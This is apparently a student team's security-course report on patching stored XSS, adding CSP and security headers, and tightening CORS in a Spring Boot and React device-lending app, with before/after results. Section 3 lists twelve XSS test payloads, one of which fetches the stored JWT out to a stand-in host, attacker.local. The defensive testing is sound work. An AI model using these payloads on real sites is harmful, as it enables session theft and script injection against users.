# [Task 3] An toàn nội dung hiển thị (Stored XSS), Security Headers/CSP, CORS & Biên tập báo cáo

**Nhóm 12 · Môn Bảo mật và An toàn Hệ thống Thông tin · 18/12/2026**  
[Issue #3](https://github.com/ATBMTT-Ecommerce-Nhom12/ecommerce-springboot-security/issues/3) · Nhánh làm việc: `feat/thuong-xss-ui-report` · Nhánh đích: `dev` · Thực hiện: **Nguyễn Thị Thương**

---

## 1. Tóm tắt kết quả đối chiếu Trước / Sau (`Before / After`)

| Hạng mục kiểm thử | Trước khi sửa (`[Before]` — `d5f4886`) | Sau khi sửa (`[After]` — `feat/thuong-xss-ui-report`) | Bằng chứng thực nghiệm |
| --- | --- | --- | --- |
| **ChatBot Markdown/HTML (`ChatAIService` + `ChatBotWidget.jsx`)** | `CommonMark` để mặc định `escapeHtml=false`, `sanitizeUrls=false`; Frontend gọi trực tiếp `dangerouslySetInnerHTML={{ __html: msg.text }}` không qua bộ lọc -> **JavaScript độc hại tự động kích hoạt ngay trên trình duyệt** (`alert` nổ trực tiếp, đọc được `sessionStorage.getItem('accessToken')`) | Backend bật `escapeHtml(true)` + `sanitizeUrls(true)` kết hợp allowlist thẻ an toàn; Frontend lọc lớp 2 bằng `DOMPurify` (`sanitizeChatHtml`) + chặn `javascript:`/`data:`; payload thuần mã độc bị từ chối `HTTP 400` -> **`0` payload thực thi được** | [Ảnh Before](before/01-chatbot-xss-before.png) · [Ảnh After](after/01-chatbot-sanitized-after.png) |
| **Báo cáo sự cố (`ErrorReport`) & Thông báo (`Notification`)** | Lưu nguyên chuỗi `<script>`, `<img onerror=...>`, `<svg/onload=...>`, `<details open ontoggle=...>`, `<body onload=...>` vào CSDL (`HTTP 201`) và trả nguyên bản qua API quản trị `/api/admin/error_report/hanlde` | Làm sạch đầu vào/đầu ra qua `HtmlSanitizerUtil.sanitizeRequiredPlainText` & `sanitizePlainText`: từ chối payload rỗng sau lọc (`HTTP 400`), giữ lại đúng nội dung tiếng Việt sạch khi trộn lẫn mã độc | [Ảnh Before](before/02-error-report-xss-before.png) · [Ảnh After](after/02-error-report-sanitized-after.png) · [Thông báo After](after/03-notification-sanitized-after.png) |
| **Danh mục Thiết bị & Thuộc tính URL ảnh (`Device.image`)** | Chấp nhận lưu cả `<img onerror=...>` trong tên thiết bị lẫn giao thức `JaVa\tScRiPt:alert(...)`, `data:text/html;base64,...`, `//evil...` vào trường `image` (`HTTP 201`) rồi gán thẳng vào `<img src={device.image}>` | Kiểm duyệt allowlist URL ở cả Backend (`HtmlSanitizerUtil.sanitizeUrl`) và toàn bộ 15 component React (`sanitizeSafeUrl`), chỉ cho phép `https://`, `http://` hoặc đường dẫn nội bộ `/...` | [Ảnh Before](before/04-devices-xss-before.png) · [Ảnh After](after/04-devices-sanitized-after.png) |
| **HTTP Security Headers & Content-Security-Policy (CWE-16)** | Thiếu hoàn toàn `Content-Security-Policy`, `Referrer-Policy`, `Permissions-Policy`, `Cross-Origin-Resource-Policy` | `SecurityHeadersFilter` gắn đồng bộ `Content-Security-Policy` (`script-src 'self'; object-src 'none'; frame-ancestors 'none'`), `X-Frame-Options: DENY`, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `Permissions-Policy`, `CORP: same-site` trên mọi phản hồi API & Vite | [Log Before](before/xss-test-results-before.txt) · [Log After](after/xss-test-results-after.txt) |
| **Chính sách CORS & Chống lộ thông tin lỗi** | `CorsConfig` đặt `allowedHeaders("*")` (`X-Custom-Attacker-Header` trả `HTTP 200`); bật `spring.jpa.show-sql: true` và trả `e.getMessage()` thô khi lỗi | Khóa chặt `allowedOrigins` + `allowedHeaders` tường minh (`X-Custom-Attacker-Header` và origin lạ đều bị chặn `HTTP 403`); tắt `show-sql`, ẩn stacktrace nội bộ | [Log Before](before/xss-test-results-before.txt) · [Log After](after/xss-test-results-after.txt) |
| **Kiểm thử tự động Maven & Build Frontend** | Chưa có bộ kiểm thử bảo mật cho XSS / Headers / CORS | **3/3 lớp kiểm thử Maven PASS** (bao gồm ma trận 12 payload XSS tự động), Vite build thành công `2081` modules (`0` lỗi) | `Task3SecurityAfterVerificationTest.java` |

---

## 2. Tra cứu và phân tích CVE tham chiếu (2024–2026, CWE-79 / CWE-16)

*(Đồng bộ đầy đủ với Kế hoạch nhóm và Báo cáo tổng hợp 48 trang)*

| Mã CVE | Ngày công bố | Điểm CVSS | Mã CWE | Nguyên nhân gốc rễ (Root Cause) | Cơ chế bản vá chuẩn & Áp dụng vào `ThietBi247` |
| --- | --- | --- | --- | --- | --- |
| **CVE-2026-59411** | 19/11/2026 | **9.1** (Critical) | CWE-306 | Cơ chế tự động cấu hình Cloud Foundry của Spring Boot vô hiệu hóa bảo mật servlet mặc định cho các endpoint Spring Boot Actuator. | Vô hiệu hóa Actuator exposure (`exclude: "*"`) trong `application.yaml` và khóa tường minh `.requestMatchers("/actuator/**").denyAll()` trong `SecurityFilterChain`. |
| **CVE-2026-40976** | 28/04/2026 | **9.1** (Critical) | CWE-862 | Vượt qua phân quyền (Authorization Bypass) đối với điểm cuối Actuator khi ứng dụng chỉ dựa vào cấu hình mặc định. | Không phụ thuộc auto-configuration mặc định; khai báo tường minh quy tắc bảo vệ trên `SecurityFilterChain` và khóa Actuator. |
| **CVE-2026-22732** | 19/03/2026 | **8.6** (High/Crit) | CWE-693 / CWE-16 | `HeaderWriterFilter` dùng `OnCommittedResponseWrapper` ghi header trễ, dẫn đến bỏ sót Security Headers (`X-Frame-Options`, `nosniff`, `Cache-Control`) khi HTTP Response commit sớm. | Xây dựng `SecurityHeadersFilter` (`OncePerRequestFilter`) gắn trước `HeaderWriterFilter` để nạp chủ động bộ 7 Security Headers & CSP ngay đầu request. |
| **CVE-2026-41845** | 08–09/06/2026 | **7.1** (High) | CWE-79 | Hàm thoát chuỗi `JavaScriptUtils.javaScriptEscape()` của Spring Framework không thoát ký tự backtick và nội suy `${...}` trong JavaScript Template Literals. | Không nội suy dữ liệu người dùng vào JS/HTML; làm sạch đầu vào qua `HtmlSanitizerUtil` và khóa `Content-Security-Policy: script-src 'self'`. |
| **CVE-2026-47877** | 27/08/2026 | **8.2** (High) | CWE-79 | Stored XSS trên trang hiển thị metadata của Spring Security Authorization Server do không thoát/làm sạch dữ liệu lưu trữ trong DB trước khi kết xuất. | Làm sạch mọi trường văn bản lưu trữ (`ErrorReport`, `Device`, `Approval`, `Task`, `Notification`) bằng `HtmlSanitizerUtil` kết hợp `DOMPurify` phía ReactJS. |
| **CVE-2026-59354 / CVE-2026-22752** | 21/04/2026 | **8.8 – 9.6** (High/Crit) | CWE-20 / CWE-79 | Stored XSS qua dữ liệu metadata/URL đăng ký động thiếu kiểm soát lược đồ `javascript:` / `data:` và thuộc tính HTML. | Áp dụng kiểm duyệt allowlist URL (chỉ nhận `http://`, `https://`, đường dẫn nội bộ `/...`) đồng bộ cả Backend (`sanitizeUrl`) và Frontend (`sanitizeSafeUrl` trên 15 component). |

---

## 3. Ma trận thực nghiệm 12 Payload XSS khác nhau trên dự án `ThietBi247`

Để đánh giá chính xác cơ chế phòng vệ của dự án thay vì chỉ thử một mẫu `<script>` đơn lẻ, nhóm đã thiết kế và bắn thử **12 payload XSS thuộc các nhóm kỹ thuật khác nhau** vào toàn bộ các điểm nhập liệu của hệ thống (`Báo cáo lỗi`, `Lý do phê duyệt / Thông báo`, `Tên/Mô tả/Ảnh thiết bị`, và `Khung ChatBot`).

> **Nhận xét kỹ thuật quan trọng rút ra khi test trên dự án:**
> 1. **Vì sao `<script>alert(1)</script>` không tự bật popup trên bảng React thường hoặc `innerHTML`?**  
>    - Trên các bảng React thông thường (`{report.description}`, `{noti.content}`, `{device.productName}`), React JSX tự động mã hóa ký tự `<` thành `&lt;` khi dựng text node. Tuy nhiên ở bản **`[Before]`**, Backend vẫn lưu nguyên mã độc vào CSDL (`HTTP 201`) và trả JSON bẩn ra ngoài (gây nguy cơ Stored XSS thứ cấp khi xuất báo cáo HTML, gửi email hoặc nhúng vào prompt AI).  
>    - Ngay cả trong `dangerouslySetInnerHTML` (`innerHTML`), đặc tả HTML5 không thực thi thẻ `<script>` chèn động, **NHƯNG** các payload dựa trên sự kiện phần tử HTML như **`XSS-03` (`<img src=x onerror=...>`), `XSS-04` (`<svg/onload=...>`), `XSS-05` (`<details open ontoggle=...>`), `XSS-06` (`<iframe srcdoc=...>`), `XSS-07` (`onmouseover`), `XSS-08` (`fetch(sessionStorage.accessToken)`), `XSS-09` (`[link](javascript:...)`)** thì **NỔ JAVASCRIPT NGAY LẬP TỨC** trên `ChatBotWidget.jsx` ở bản `[Before]`!
> 2. **Ở bản `[After]`**, cả 12/12 payload đều bị chặn đứng từ tầng Backend (`HtmlSanitizerUtil`), khóa lặp ở tầng Frontend (`DOMPurify` + `sanitizeSafeUrl`) và khóa lớp cuối ở trình duyệt (`Content-Security-Policy: script-src 'self'`).

| Mã | Nhóm kỹ thuật XSS | Chuỗi Payload thử nghiệm | Kết quả thực tế trên `[Before]` (`d5f4886`) | Kết quả thực tế trên `[After]` (Đã vá) |
| --- | --- | --- | --- | --- |
| **XSS-01** | Thẻ `<script>` thuần | `<script>alert('XSS_01_SCRIPT')</script>` | **Lọt vào DB (`HTTP 201`)**: lưu nguyên chuỗi `<script>...` vào bảng `error_report`. (React JSX tự escape khi in chữ, HTML5 chặn `<script>` qua `innerHTML`). | **Chặn ngay từ API (`HTTP 400`)**: chuỗi rỗng sau khi lọc mã độc nên bị từ chối lưu vào DB; ChatBot trả thông báo từ chối an toàn. |
| **XSS-02** | Văn bản tiếng Việt trộn `<script>` | `Màn hình bị nhấp nháy <script>alert('XSS_02_STORED')</script>` | **Lọt vào DB (`HTTP 201`)**: lưu cả câu lẫn thẻ `<script>...` vào CSDL và hiển thị nguyên chuỗi mã độc trên trang Admin `/admin/settings`. | **Đã làm sạch (`HTTP 201`)**: cắt bỏ hoàn toàn khối `<script>...</script>`, chỉ lưu đúng chuỗi sạch `"Màn hình bị nhấp nháy"`. |
| **XSS-03** | Sự kiện lỗi ảnh `<img onerror>` (Auto-trigger) | `<img src=x onerror="alert('XSS_03_IMG_ONERROR')">` | **THỰC THI JS TRỰC TIẾP TRÊN CHATBOT!** `CommonMark` giữ nguyên thẻ `<img onerror=...>` đưa vào `dangerouslySetInnerHTML` làm nổ `alert('XSS_03_IMG_ONERROR')` ngay không cần click; đồng thời lưu bẩn vào DB (`HTTP 201`). | **Chặn hoàn toàn (`0` alert)**: Báo cáo lỗi từ chối `HTTP 400`; `ChatAIService` mã hóa thành `&lt;img...&gt;` và `DOMPurify` cấm thẻ `img`/`onerror`. |
| **XSS-04** | Đồ họa vector `<svg/onload>` | `<svg/onload="alert('XSS_04_SVG_ONLOAD')">` | **THỰC THI JS TRÊN `dangerouslySetInnerHTML` & LỌT DB (`HTTP 201`)**: sự kiện `onload` của `<svg>` tự chạy khi chèn vào DOM ChatBot. | **Chặn hoàn toàn**: Báo cáo lỗi từ chối `HTTP 400`; Backend & `DOMPurify` loại bỏ thẻ `<svg>` và thuộc tính `onload`. |
| **XSS-05** | Thẻ HTML5 `<details open ontoggle>` tự chạy | `<details open ontoggle="alert('XSS_05_DETAILS_ONTOGGLE')">Chi tiết lỗi nguồn</details>` | **THỰC THI JS TRỰC TIẾP TRÊN CHATBOT!** Thuộc tính `open` kích hoạt sự kiện `ontoggle` ngay khi bong bóng chat xuất hiện (`window.__xssAlerts` ghi nhận nổ ngay lập tức); lưu bẩn vào DB (`HTTP 201`). | **Đã làm sạch (`0` alert)**: DB chỉ lưu văn bản sạch `"Chi tiết lỗi nguồn"`; ChatBot không dựng thẻ `<details>` hay `ontoggle`. |
| **XSS-06** | Khung nhúng `<iframe srcdoc>` | `<iframe srcdoc="<script>alert('XSS_06_IFRAME_SRCDOC')</script>"></iframe>` | **NGUY HIỂM CAO (`HTTP 201`)**: `<script>` đặt bên trong `srcdoc` của `<iframe>` vượt qua giới hạn `innerHTML` của HTML5 và tự thực thi JS nếu không có CSP/DOMPurify! | **Chặn 3 lớp**: API từ chối `HTTP 400`; `HtmlSanitizerUtil` & `DOMPurify` xóa `iframe`/`srcdoc`; CSP `script-src 'self'` chặn inline script. |
| **XSS-07** | Sự kiện chuột `<a onmouseover>` | `<a href="https://thietbi247.vn" onmouseover="alert('XSS_07_MOUSEOVER')">Di chuột xem mô tả lỗi</a>` | **Lọt vào ChatBot & DB (`HTTP 201`)**: khi người dùng rê chuột qua liên kết trong ChatBot, mã JS trong `onmouseover` lập tức kích hoạt. | **Đã làm sạch**: DB chỉ lưu `"Di chuột xem mô tả lỗi"`; allowlist HTML của ChatBot chỉ giữ `href` hợp lệ và tự gắn `rel="noopener noreferrer"`, xóa sạch mọi `on*=`. |
| **XSS-08** | Đánh cắp JWT từ `sessionStorage` | `Lỗi cổng sạc <img src=x onerror="fetch('http://attacker.local/steal?jwt='+sessionStorage.getItem('accessToken'))">` | **ĐÁNH CẮP ĐƯỢC JWT TRÊN CHATBOT & LỌT DB (`HTTP 201`)**: dự án lưu JWT tại `sessionStorage.getItem('accessToken')`, nên khi `onerror` nổ trên DOM, mã độc đọc trọn chuỗi `eyJhbGciOiJIUzUxMiJ9...` và gửi ra ngoài! | **Chặn hoàn toàn**: DB chỉ lưu `"Lỗi cổng sạc"`; ChatBot chặn `<img onerror>`; ngoài ra `CSP connect-src 'self' http://localhost:8081 http://localhost:5173` chặn kết nối `fetch` tới máy chủ lạ `attacker.local`! |
| **XSS-09** | Liên kết Markdown `[text](javascript:...)` | `[Bấm vào đây để sửa lỗi](javascript:alert(sessionStorage.getItem('accessToken')))` | **TẠO LINK ĐỘC TRONG CHATBOT**: `CommonMark` mặc định (`sanitizeUrls=false`) xuất ra `<a href="javascript:alert(...)">`, hễ người dùng bấm vào link trong khung chat là mã độc chạy ngay. | **Vô hiệu hóa hoàn toàn**: `sanitizeUrls(true)` + `extractSafeHref()` + hook `DOMPurify` lột bỏ `href="javascript:..."`, biến thành thẻ `<a>Bấm vào đây để sửa lỗi</a>` vô hại. |
| **XSS-10** | Giả thức `JaVa\tScRiPt:` (trộn hoa-thường + ký tự Tab) | `JaVa	ScRiPt:alert('XSS_10_BYPASS')` (trường `Device.image`) | **Lọt vào DB (`HTTP 201`)**: `Device.image` lưu nguyên chuỗi `JaVa\tScRiPt:alert(...)` và truyền thẳng vào `<img src={device.image}>` trên 15 màn hình React. | **Chặn triệt để**: cả `HtmlSanitizerUtil.sanitizeUrl` và `sanitizeSafeUrl` xóa ký tự điều khiển/khoảng trắng trước khi kiểm tra allowlist -> trả về `""` và hiển thị ảnh mặc định `/fallback-image.jpg`. |
| **XSS-11** | Chuỗi `data:text/html;base64,...` | `data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTXzExX0RBVEEnKTwvc2NyaXB0Pg==` (`Device.image`) | **Lọt vào DB (`HTTP 201`)**: lưu nguyên chuỗi `data:text/html;base64,...` vào trường `image` của thiết bị. | **Chặn triệt để**: từ chối mọi URI `data:` trong `Device.image` và liên kết `<a href>`, ép về chuỗi rỗng `""`. |
| **XSS-12** | Thẻ `<body onload>` & URL tương đối giao thức `//evil` | `<body onload="alert('XSS_12_BODY')">Thiết bị hỏng cáp HDMI</body>` & `image="//evil.attacker.local/xss.svg"` | **Lọt cả 2 vào DB (`HTTP 201`)**: bảng quản trị hiện nguyên thẻ `<body onload=...>` và trình duyệt tự tải tài nguyên ngoài qua `//evil.attacker.local/xss.svg`. | **Đã làm sạch cả 2**: `description` chỉ còn `"Thiết bị hỏng cáp HDMI"`; đường dẫn bắt đầu bằng hai dấu gạch chéo `//` bị `sanitizeUrl` chặn về `""`. |

Chi tiết bản ghi đầy đủ của toàn bộ phép thử và tài liệu kiểm thử Postman xem tại:
- Bản ghi trước khi vá: [`docs/issue-3/before/xss-test-results-before.txt`](before/xss-test-results-before.txt)
- Bản ghi sau khi vá: [`docs/issue-3/after/xss-test-results-after.txt`](after/xss-test-results-after.txt)
- Tập hợp Test Case Postman: [`docs/issue-3/json_Task3_Postman.md`](json_Task3_Postman.md)
- Báo cáo kiểm thử Before vs After: [`docs/issue-3/Bao_cao_Kiem_thu_Before_After_Task3.docx`](Bao_cao_Kiem_thu_Before_After_Task3.docx)

---

## 4. Hình ảnh giao diện Web thực tế Trước và Sau khi khắc phục

### 4.1. Tương tác ChatBot (`ChatBotWidget.jsx` + `ChatAIService.java`)

| Trước khi sửa (`[Before]`) — XSS tự động kích hoạt, đọc được JWT trong `sessionStorage` | Sau khi sửa (`[After]`) — Lọc sạch mã độc 2 lớp, từ chối payload thuần XSS (`HTTP 400`) |
| --- | --- |
| ![ChatBot Before](before/01-chatbot-xss-before.png) | ![ChatBot After](after/01-chatbot-sanitized-after.png) |

### 4.2. Bảng quản lý Báo cáo sự cố (`/admin/settings` — `AdminErrorHandle.jsx`)

| Trước khi sửa (`[Before]`) — Dữ liệu mã độc lưu thô trong CSDL và trả ra bảng quản trị | Sau khi sửa (`[After]`) — Chỉ lưu nội dung tiếng Việt hợp lệ sau khi cắt bỏ toàn bộ mã độc |
| --- | --- |
| ![Error Report Before](before/02-error-report-xss-before.png) | ![Error Report After](after/02-error-report-sanitized-after.png) |

### 4.3. Danh sách Thiết bị & Kiểm soát URL hình ảnh (`/devices` — `DeviceList.jsx`)

| Trước khi sửa (`[Before]`) — Lưu nguyên `<img onerror=...>` và `<script>` trong tên/mô tả thiết bị | Sau khi sửa (`[After]`) — Tên, mô tả và đường dẫn ảnh đều được chuẩn hóa an toàn |
| --- | --- |
| ![Devices Before](before/04-devices-xss-before.png) | ![Devices After](after/04-devices-sanitized-after.png) |

### 4.4. Trang Nội dung Thông báo của Người dùng (`/notification` — `NotificationList.jsx`)

| Trước khi sửa (`[Before]`) | Sau khi sửa (`[After]`) — Lý do phê duyệt chứa `<script>` / `<img onerror>` đã được làm sạch |
| --- | --- |
| ![Notification Before](before/03-notification-xss-before.png) | ![Notification After](after/03-notification-sanitized-after.png) |

---

## 5. Các thành phần mã nguồn đã triển khai

### Backend (`quan_ly_thiet_bi_muon/backend`)
1. `src/main/java/com/thietbi247/backend/util/HtmlSanitizerUtil.java`: Tiện ích làm sạch văn bản thuần (`sanitizePlainText`, `sanitizeRequiredPlainText`), kiểm duyệt allowlist URL (`sanitizeUrl`) và kết xuất Markdown sang HTML an toàn (`renderSafeMarkdownToHtml` với `escapeHtml(true)` + `sanitizeUrls(true)` + bộ lọc thẻ cho phép).
2. Tích hợp làm sạch dữ liệu tại 8 dịch vụ/tiến trình nghiệp vụ: `ChatAIService`, `ErrorReportService`, `DeviceService`, `ApprovalService`, `TaskService`, `CategoryService`, `RequestBorrowService`, `DueDateScheduler`.
3. `src/main/java/com/thietbi247/backend/config/SecurityHeadersFilter.java` & `SecurityConfig.java`: Ghi đồng bộ `Content-Security-Policy`, `X-Frame-Options: DENY`, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `Permissions-Policy`, `Cross-Origin-Resource-Policy: same-site`, `Cache-Control: no-store`.
4. `src/main/java/com/thietbi247/backend/config/CorsConfig.java`, `GlobalExceptionHandler.java`, `ImageUploadController.java`, `application.yaml`, `application-demo-h2.yaml`: Khóa chặt CORS allowlist, tắt lộ SQL/stacktrace và hỗ trợ chạy thử nhanh bằng H2 (`demo-h2`).
5. `src/test/java/com/thietbi247/backend/Task3SecurityAfterVerificationTest.java`: Bộ kiểm thử tự động xác minh Security Headers, Strict CORS và ma trận 12 payload XSS.

### Frontend (`quan_ly_thiet_bi_muon/frontend`)
1. `src/utils/sanitizeHtml.js`: Cấu hình `DOMPurify` (`SAFE_CHAT_CONFIG` + hook `afterSanitizeAttributes`) và hàm `sanitizeSafeUrl` kiểm tra giao thức ảnh/liên kết.
2. `src/components/shared/ChatBotWidget.jsx` & `src/services/admin/ChatBotService.js`: Sửa cổng kết nối API về `8081`, bọc `sanitizeChatHtml(msg.text)` trước `dangerouslySetInnerHTML` và hiển thị rõ cảnh báo khi tin nhắn vi phạm bộ lọc (`HTTP 400`).
3. Bọc `sanitizeSafeUrl` trên toàn bộ 15 component React hiển thị ảnh động (`DeviceList`, `ProductDetailView`, `RequestBorrow`, `NotificationList`, `DeviceManagement`, `DeviceReport`, `HistoryPage`, `AdminDevices`, `AdminApproval`, `AdminErrorHandle`, `HistoryTable`, `TechnicianDashboard`, `TechnicianToday`, `TechnicianTasksHistory`, `ChatBotWidget`).
4. `vite.config.mjs` & `index.html`: Bổ sung HTTP Security Headers cho môi trường Vite và thẻ `<meta http-equiv="Content-Security-Policy">`.

---

## 6. Hướng dẫn chạy kiểm thử tự động & Lưu ý tích hợp nhánh `dev`

### Chạy kiểm thử tự động

```powershell
# 1. Kiểm thử Backend (Security Headers + CORS + Ma trận 12 Payload XSS)
Push-Location .\quan_ly_thiet_bi_muon\backend
.\mvnw.cmd test
Pop-Location

# 2. Kiểm tra đóng gói Frontend React + Vite
Push-Location .\quan_ly_thiet_bi_muon\frontend
npm run build
Pop-Location
```

Xem hướng dẫn chạy Web trực tiếp và copy-paste từng payload XSS để demo cho giảng viên tại [`docs/issue-3/DEMO_SCRIPT.md`](DEMO_SCRIPT.md).

### Lưu ý cho Nhóm trưởng khi gộp (Merge) vào nhánh `dev`
- **Quy tắc `/actuator/**` trong `SecurityConfig.java`:** Trên nhánh Task 3 độc lập, `/actuator/**` đang đặt `.denyAll()` để phòng vệ theo CVE-2024-38821 khi chưa có cấu hình phân quyền Actuator riêng. Khi gộp chung với **Issue #5 (`feat/txt-test-logs`)**, có thể giữ quy tắc chi tiết của Issue #5 (`/actuator/health` công khai trả trạng thái cơ bản `{"status":"UP"}` và `/actuator/**` yêu cầu `hasRole("ADMIN")`).
- **Cấu hình `application-demo-h2.yaml` & `pom.xml` (`h2` runtime):** Đã đồng bộ cùng tên profile `demo-h2` với nhánh Issue #5 và thêm `hibernate.max_fetch_depth: 2` (đồng bộ với Issue #1) để tránh truy vấn nối bảng quá sâu trên H2.
